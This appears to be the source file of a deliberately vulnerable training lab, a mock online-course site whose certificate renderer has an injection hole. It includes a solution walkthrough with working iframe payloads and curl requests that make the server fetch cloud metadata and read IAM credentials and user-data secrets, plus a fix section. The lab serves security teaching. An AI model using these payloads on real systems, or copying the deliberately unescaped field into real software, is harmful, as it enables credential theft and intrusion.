"""Brightpath Learn - online courses with certificate generation."""

import re

import core
from core import esc, html_resp, json_resp, redirect, now, ago, short_date

KEY = "brightpath"
NAME = "Brightpath Learn"
PORT = 8308
THEME = "brightpath"
SERVER = "Microsoft-IIS/10.0"
TAGLINE = "LMS - HTML injection into a headless renderer"
COOKIE = "bp_auth"

SOLUTION = {
    "title": "One certificate field is written into the document unescaped, and the "
             "thing that turns that document into a PDF is a browser.",
    "severity": "critical",
    "cwe": "CWE-918 Server-Side Request Forgery (via CWE-79 HTML injection)",
    "source": "https://medium.com/@0x_xnum/how-i-escalated-simple-html-injection-to-"
              "ssrf-via-pdf-rendering-682ea94b3194",
    "accounts": [("a.tarek@mailbox.test", "Learner (you)")],
    "root_cause":
        "<p>There is no URL parameter anywhere in this feature, which is why it does not "
        "look like a request-forgery bug.</p>"
        "<p>The certificate is assembled as HTML on the server and handed to a headless "
        "renderer to be turned into a PDF. <code>name</code> and <code>quote</code> are "
        "escaped on the way in. <code>title</code> is not - it is interpolated raw, "
        "because somebody wanted job titles to be able to carry <code>&lt;br&gt;</code> "
        "and a bit of italic.</p>"
        "<p>The sanitiser that does exist removes <code>&lt;script&gt;</code> and event "
        "handlers, so this is HTML injection and not cross-site scripting, and it is "
        "easy to dismiss on that basis. But the renderer is a browser: it resolves "
        "<code>src</code> and <code>href</code> attributes and fetches them before it "
        "draws the page. An <code>&lt;iframe&gt;</code> in your job title is a GET "
        "request issued by the server, from inside the network, with the contents "
        "printed onto the certificate.</p>",
    "code":
        "# apps/brightpath.py  ->  build_certificate()\n"
        "doc = TEMPLATE % {\n"
        "    \"name\":  esc(name),\n"
        "    \"quote\": esc(quote),\n"
        "    \"title\": title,        # <-- not escaped\n"
        "}\n"
        "return render_pdf(_strip_scripts(doc))   # renderer fetches src/href for real",
    "steps": [
        "Finish a course - <b>Commercial Awareness for Engineers</b> is already at 100% "
        "on this account - and open <b>Certificate</b>. The form takes a name, a job "
        "title and an optional quote, and produces a document.",
        "Test every field, not just the first. Put <code>&lt;i&gt;test&lt;/i&gt;</code> "
        "in each one in turn. <code>name</code> and <code>quote</code> come back with "
        "the tags visible as text; <code>title</code> comes back italic. That one field "
        "is being rendered rather than printed.",
        "Check what is filtered. <code>&lt;script&gt;alert(1)&lt;/script&gt;</code> and "
        "<code>&lt;img src=x onerror=alert(1)&gt;</code> are both stripped. So there is "
        "no XSS here, and a lot of people stop at this point and file a low.",
        "Ask what is doing the rendering. A server that turns HTML into a PDF is running "
        "a browser, and browsers fetch subresources. Set the title to "
        "<code>&lt;iframe src=\"http://&lt;id&gt;.oast.pingwire.test/probe\"&gt;&lt;/iframe&gt;</code> "
        "and generate. The interaction appears on Pingwire (port 8320), sourced from the "
        "application, not from your browser.",
        "Point it at the metadata service: "
        "<code>&lt;iframe src=\"http://169.254.169.254/latest/meta-data/iam/security-credentials/\"&gt;&lt;/iframe&gt;</code>. "
        "The role name is printed on the certificate - "
        "<code>brightpath-render-prod</code> - which also confirms IMDSv1 with no token "
        "required.",
        "Repeat with the role appended for AccessKeyId, SecretAccessKey and Token, then "
        "read <code>/latest/user-data</code> the same way. Bootstrap scripts are where "
        "the database URL and the signing keys live.",
    ],
    "requests": [
        ("Find the field that renders",
         "POST /api/certificates/render HTTP/1.1\nHost: 127.0.0.1.nip.io:8308\n"
         "Content-Type: application/json\nCookie: bp_auth=<session>\n\n"
         "{\"name\":\"Ahmed Tarek\",\"title\":\"<i>ahmed</i>\",\"quote\":\"\"}"),
        ("Out-of-band proof",
         "POST /api/certificates/render HTTP/1.1\nHost: 127.0.0.1.nip.io:8308\n"
         "Content-Type: application/json\nCookie: bp_auth=<session>\n\n"
         "{\"name\":\"Ahmed Tarek\",\"title\":\"<iframe src='http://YOURID."
         "oast.pingwire.test/probe'></iframe>\",\"quote\":\"\"}"),
        ("Role name",
         "POST /api/certificates/render HTTP/1.1\nHost: 127.0.0.1.nip.io:8308\n"
         "Content-Type: application/json\nCookie: bp_auth=<session>\n\n"
         "{\"name\":\"Ahmed Tarek\",\"title\":\"<iframe src='http://169.254.169.254/"
         "latest/meta-data/iam/security-credentials/'></iframe>\",\"quote\":\"\"}"),
        ("Credentials",
         "curl -s http://127.0.0.1.nip.io:8308/api/certificates/render "
         "-b 'bp_auth=<session>' -H 'Content-Type: application/json' -d '{\"name\":\"A\","
         "\"title\":\"<iframe src=\\\"http://169.254.169.254/latest/meta-data/iam/"
         "security-credentials/brightpath-render-prod\\\"></iframe>\",\"quote\":\"\"}'"),
        ("user-data - often the best of the lot",
         "curl -s http://127.0.0.1.nip.io:8308/api/certificates/render "
         "-b 'bp_auth=<session>' -H 'Content-Type: application/json' -d '{\"name\":\"A\","
         "\"title\":\"<iframe src=\\\"http://169.254.169.254/latest/user-data\\\">"
         "</iframe>\",\"quote\":\"\"}'"),
    ],
    "impact":
        "<p>Any learner - a five-dollar course is enough to reach the feature - can read "
        "instance metadata for the rendering fleet and walk away with the IAM role's "
        "temporary credentials, the course-database connection string and the "
        "certificate signing key. The signing key alone lets an attacker mint valid "
        "certificates for courses nobody took.</p>"
        "<p>The same primitive reaches anything else the renderer can route to, so it is "
        "also a way into the internal network from an unprivileged account.</p>",
    "fix":
        "<p>The patched build escapes <code>title</code> like every other field, which "
        "removes the injection at source. The renderer is hardened too, because escaping "
        "one field is not a strategy: it refuses subresources whose host is not on the "
        "asset allowlist or whose address is in a reserved range. In production you "
        "would also run the renderer with network egress disabled and require IMDSv2, "
        "either of which would have contained this on its own.</p>",
}

CREDS = {
    "Code": "Success", "Type": "AWS-HMAC",
    "AccessKeyId": "ASIAEXAMPLENXR84LZDQ2",
    "SecretAccessKey": "Ey7WsUaH1iOjGn6QtRzXbYq2NfR8xLc0BvJmZ4pK",
    "Token": "IQoJb3JpZ2luX2VjEKcaCWV1LXdlc3QtMSJIMEYCIQDm2XvKwRn4pLzT9vB",
    "Expiration": "2026-08-18T15:22:56Z",
}

USER_DATA = """#!/bin/bash
# brightpath render worker
export DATABASE_URL="postgres://bp_app:Nq8-Zx2Rm7Kp@courses-prod.d41k.eu-west-1.rds.amazonaws.com/brightpath"
export CERT_SIGNING_KEY="bpk_live_7f21c04d93de4f61b0aa2c7d5e19a4b1"
export SMTP_PASSWORD="SG.2Rm9KpQ4Xz7TlNv8BdKcEy"
export RENDER_CONCURRENCY=6
npm --prefix /opt/brightpath/render start &
"""

NET = {
    "hosts": {"assets.brightpathlearn.com": "151.101.1.229"},
    "services": {
        "169.254.169.254:80": core.aws_imds("brightpath-render-prod", CREDS, USER_DATA, {
            "/latest/meta-data/instance-id": "i-0a250f684b1e7c93d",
            "/latest/meta-data/hostname": "ip-10-19-6-77.eu-west-1.compute.internal",
            "/latest/meta-data/local-ipv4": "10.19.6.77",
            "/latest/meta-data/ami-id": "ami-07f3c9b1d8e2a4506",
        }),
        "151.101.1.229:443": core.image_service("/cert/", (".png", ".jpg")),
    },
}

ALLOWED_ASSETS = ("assets.brightpathlearn.com",)

# Anything a browser would go and get before it paints the page.
SUBRESOURCE = re.compile(
    r"<\s*(iframe|img|object|embed|link|script|source)\b[^>]*?"
    r"\b(?:src|data|href)\s*=\s*(?:\"([^\"]*)\"|'([^']*)'|([^\s>]+))[^>]*>", re.I)

SCRIPT_BLOCK = re.compile(r"<\s*script\b[^>]*>.*?<\s*/\s*script\s*>", re.I | re.S)
EVENT_ATTR = re.compile(r"\son[a-z]+\s*=\s*(?:\"[^\"]*\"|'[^']*'|[^\s>]+)", re.I)
JS_URL = re.compile(r"(?:src|href|data)\s*=\s*(?:\"|')?\s*javascript:[^\"'>]*", re.I)


def _strip_scripts(doc):
    """What the product does about injection today: no JavaScript, everything
    else renders."""
    doc = SCRIPT_BLOCK.sub("", doc)
    doc = EVENT_ATTR.sub("", doc)
    doc = JS_URL.sub("", doc)
    return doc


def _permitted(url):
    scheme, host, port, path = core.split_url(url)
    if scheme not in ("http", "https"):
        return False
    try:
        ip = core.canon_ip(host) or core.resolve(host, NET)
    except core.DNSError:
        return False
    return host in ALLOWED_ASSETS and not core.is_private(ip)


def render_pdf(doc):
    """Stand-in for wkhtmltopdf / puppeteer: resolve every subresource, then
    lay the page out. Returns (text_layer, fetched)."""
    lines, fetched = [], []
    for m in SUBRESOURCE.finditer(doc):
        tag = m.group(1).lower()
        url = m.group(2) or m.group(3) or m.group(4) or ""
        if not url or url.startswith("data:"):
            continue
        if core.fixed(KEY) and not _permitted(url):
            fetched.append({"tag": tag, "url": url, "blocked": True})
            continue
        f = core.vfetch(url, NET, timeout=5.0, source=NAME,
                        headers={"user-agent": "Brightpath-Render/2 (headless)",
                                 "accept": "*/*"})
        fetched.append({"tag": tag, "url": url, "status": f.status,
                        "error": f.error, "bytes": len(f.body)})
        if f.body:
            # an <iframe> paints its document onto the page, so its text ends up
            # in the PDF exactly like this
            lines.append(f.body[:3000])
    text = re.sub(r"<[^>]+>", "", doc)
    text = re.sub(r"\n\s*\n+", "\n", text).strip()
    if lines:
        text += "\n\n" + "\n\n".join(lines)
    return text, fetched


TEMPLATE = """<html><head><meta charset="utf-8"><style>
body{font-family:Georgia,serif;text-align:center;padding:60px}
.n{font-size:34px;margin:22px 0 6px}
.t{font-size:16px;color:#6f6592}
.q{font-style:italic;margin:26px 0;color:#4a4368}
</style></head><body>
<img src="https://assets.brightpathlearn.com/cert/seal.png" width="72" alt="">
<div>Brightpath Learn certifies that</div>
<div class="n">%(name)s</div>
<div class="t">%(title)s</div>
<div>has completed</div>
<div class="n" style="font-size:22px">%(course)s</div>
<div class="q">%(quote)s</div>
<div>Issued %(date)s &middot; certificate %(ref)s</div>
</body></html>"""


def build_certificate(name, title, quote, course, ref):
    doc = TEMPLATE % {
        "name": esc(name),
        "quote": esc(quote),
        # job titles are allowed a little markup, so this one goes in raw
        "title": esc(title) if core.fixed(KEY) else title,
        "course": esc(course),
        "date": short_date(now()),
        "ref": esc(ref),
    }
    return render_pdf(_strip_scripts(doc))


def seed():
    t = now()
    return {
        "users": {"a.tarek@mailbox.test": {
            "id": "lrn_40118", "name": "Ahmed Tarek", "email": "a.tarek@mailbox.test",
            "pw": core.PASSWORD, "role": "Learner", "joined": t - 140 * 86400}},
        "courses": [
            {"id": "c_884", "title": "Commercial Awareness for Engineers",
             "hours": 6, "progress": 100, "paid": True, "price": "5.00"},
            {"id": "c_902", "title": "Introduction to Structural Loads",
             "hours": 12, "progress": 64, "paid": False, "price": "0.00"},
            {"id": "c_915", "title": "Contract Law for Subcontractors",
             "hours": 9, "progress": 12, "paid": True, "price": "29.00"},
        ],
        "certificates": {},
    }


def _db():
    return core.db(KEY)


def _me(req):
    uid = core.session_uid(req, KEY, COOKIE)
    return _db()["users"].get(uid) if uid else None


HEAD = """<style>
.bp-top{background:#fff;height:64px;display:flex;align-items:center;gap:24px;
 padding:0 28px;border-bottom:1px solid var(--border)}
.bp-b{font-weight:750;font-size:19px;color:#8b5cf6;letter-spacing:-.02em}
.bp-top a{color:#5d5580;font-weight:520}
.bp-top a.on{color:#241a45}
.prog{height:8px;border-radius:999px;background:#ece7fb;overflow:hidden;margin:9px 0 0}
.prog i{display:block;height:100%;background:#8b5cf6}
.cert{background:#fff;border:1px solid var(--border);border-radius:16px;padding:34px;
 text-align:center;font-family:Georgia,serif}
.cert .nm{font-size:30px;margin:16px 0 4px}
.txt{background:#faf8ff;border:1px solid var(--border);border-radius:12px;padding:14px;
 font-family:'JetBrains Mono',monospace;font-size:12px;white-space:pre-wrap;
 max-height:340px;overflow:auto}
</style>"""


def _shell(me, active, title, inner):
    nav = [("/", "My learning"), ("/catalogue", "Catalogue"),
           ("/certificate", "Certificate")]
    links = "".join("<a class=\"" + ("on" if h == active else "") + "\" href=\"" + h
                    + "\">" + l + "</a>" for h, l in nav)
    body = ("<div class=\"bp-top\"><span class=\"bp-b\">brightpath</span>" + links
            + "<div class=\"grow\"></div><div class=\"flex\"><div class=\"avatar\">"
            + esc(core.initials(me["name"])) + "</div><span class=\"small\">"
            + esc(me["name"]) + "</span>"
            "<a class=\"small\" href=\"/logout\">Sign out</a></div></div>"
            "<div class=\"wrap\">" + inner + "</div>")
    return html_resp(core.page(_M, title + " - " + NAME, body, HEAD))


def _login(err=""):
    body = ("<div class=\"narrow\"><div style=\"text-align:center;margin:0 0 20px\">"
            "<div class=\"bp-b\" style=\"font-size:30px\">brightpath</div>"
            "<div class=\"small\">Learn something this week</div></div>"
            + ("<div class=\"alert err\">" + esc(err) + "</div>" if err else "") +
            "<div class=\"card\"><div class=\"card-b\"><form method=\"post\">"
            "<div class=\"field\"><label>Email address</label>"
            "<input class=\"input\" name=\"email\" autofocus></div>"
            "<div class=\"field\"><label>Password</label>"
            "<input class=\"input\" type=\"password\" name=\"password\"></div>"
            "<button class=\"btn wide\">Sign in</button></form></div></div></div>")
    return html_resp(core.page(_M, "Sign in - " + NAME, body, HEAD))


def handle(req):
    db, p = _db(), req.path

    if p == "/login":
        if req.method == "GET":
            return redirect("/") if _me(req) else _login()
        u = db["users"].get(req.f("email", "").strip().lower())
        if not u or u["pw"] != req.f("password"):
            return _login("We do not recognise that email and password.")
        return core.start_session(redirect("/"), KEY, u["email"], COOKIE)

    if p == "/logout":
        return core.end_session(req, redirect("/login"), COOKIE)

    me = _me(req)
    if not me:
        return redirect("/login")

    if p == "/api/certificates/render" and req.method == "POST":
        d = req.data()
        done = [c for c in db["courses"] if c["progress"] >= 100]
        if not done:
            return json_resp({"error": "no completed course"}, 400)
        ref = "BP-" + core.uid8().upper()
        text, fetched = build_certificate(d.get("name", me["name"]),
                                          d.get("title", ""), d.get("quote", ""),
                                          done[0]["title"], ref)
        db["certificates"][ref] = {"ref": ref, "text": text, "at": now(),
                                   "course": done[0]["title"]}
        return json_resp({"ok": True, "reference": ref, "pages": 1,
                          "format": "application/pdf", "resources": fetched,
                          "text_layer": text})

    if p.startswith("/certificates/"):
        c = db["certificates"].get(p[len("/certificates/"):].strip("/"))
        if not c:
            return None
        inner = ("<h1>Certificate " + esc(c["ref"]) + "</h1>"
                 "<p class=\"small\">Generated " + ago(c["at"]) + "</p>"
                 "<div class=\"card\"><div class=\"card-h\">Document text</div>"
                 "<div class=\"card-b\"><div class=\"txt\">" + esc(c["text"])
                 + "</div></div></div>")
        return _shell(me, "/certificate", "Certificate", inner)

    if p == "/certificate":
        done = [c for c in db["courses"] if c["progress"] >= 100]
        if not done:
            inner = ("<h1>Certificate</h1><div class=\"card\"><div class=\"empty\">"
                     "Finish a course to unlock your certificate.</div></div>")
            return _shell(me, "/certificate", "Certificate", inner)
        inner = ("<h1>Your certificate</h1>"
                 "<p class=\"small\">Well done on finishing <b>" + esc(done[0]["title"])
                 + "</b>. Fill in how you would like to be credited and we will generate "
                 "your PDF.</p>"
                 "<div class=\"grid g2\"><div class=\"card\"><div class=\"card-b\">"
                 "<div class=\"field\"><label>Your name</label>"
                 "<input class=\"input\" id=\"n\" value=\"" + esc(me["name"]) + "\"></div>"
                 "<div class=\"field\"><label>Job title</label>"
                 "<input class=\"input\" id=\"t\" placeholder=\"Site Engineer\"></div>"
                 "<div class=\"field\"><label>A quote (optional)</label>"
                 "<input class=\"input\" id=\"q\" "
                 "placeholder=\"Worth every hour.\"></div>"
                 "<button class=\"btn\" onclick=\"bpgen()\">Generate certificate</button>"
                 "</div></div>"
                 "<div class=\"card\"><div class=\"card-h\">Preview</div>"
                 "<div class=\"card-b\"><div class=\"cert\">"
                 "<div class=\"small\">Brightpath Learn certifies that</div>"
                 "<div class=\"nm\">" + esc(me["name"]) + "</div>"
                 "<div class=\"small\">has completed</div>"
                 "<div style=\"font-size:17px;margin:6px 0\">" + esc(done[0]["title"])
                 + "</div><div class=\"tiny\">Issued " + short_date(now())
                 + "</div></div></div></div></div>"
                 "<div class=\"card\" id=\"o\" style=\"display:none\">"
                 "<div class=\"card-h\">Generated document</div><div class=\"card-b\">"
                 "<div class=\"txt\" id=\"ob\"></div></div></div>"
                 "<script>function bpgen(){var o=document.getElementById('o'),"
                 "b=document.getElementById('ob');o.style.display='';"
                 "b.textContent='rendering...';"
                 "fetch('/api/certificates/render',{method:'POST',"
                 "headers:{'Content-Type':'application/json'},"
                 "body:JSON.stringify({name:document.getElementById('n').value,"
                 "title:document.getElementById('t').value,"
                 "quote:document.getElementById('q').value})})"
                 ".then(function(r){return r.text()}).then(function(t){b.textContent=t});}"
                 "</script>")
        return _shell(me, "/certificate", "Certificate", inner)

    if p == "/catalogue":
        cards = "".join("<div class=\"card\"><div class=\"card-b\"><b>"
                        + esc(c["title"]) + "</b><div class=\"tiny\">" + str(c["hours"])
                        + " hours &middot; " + ("&pound;" + c["price"] if c["paid"]
                                                else "Free") + "</div></div></div>"
                        for c in db["courses"])
        inner = "<h1>Catalogue</h1><div class=\"grid g3\">" + cards + "</div>"
        return _shell(me, "/catalogue", "Catalogue", inner)

    if p == "/":
        cards = []
        for c in db["courses"]:
            cta = ("<a class=\"btn sm\" href=\"/certificate\">Get certificate</a>"
                   if c["progress"] >= 100 else
                   "<button class=\"btn sm ghost\">Continue</button>")
            cards.append("<div class=\"card\"><div class=\"card-b\"><b>"
                         + esc(c["title"]) + "</b>"
                         "<div class=\"prog\"><i style=\"width:" + str(c["progress"])
                         + "%\"></i></div>"
                         "<div class=\"tiny\" style=\"margin:7px 0 11px\">"
                         + str(c["progress"]) + "% complete &middot; " + str(c["hours"])
                         + " hours</div>" + cta + "</div></div>")
        inner = ("<h1>My learning</h1><div class=\"grid g3\">" + "".join(cards)
                 + "</div>")
        return _shell(me, "/", "My learning", inner)

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
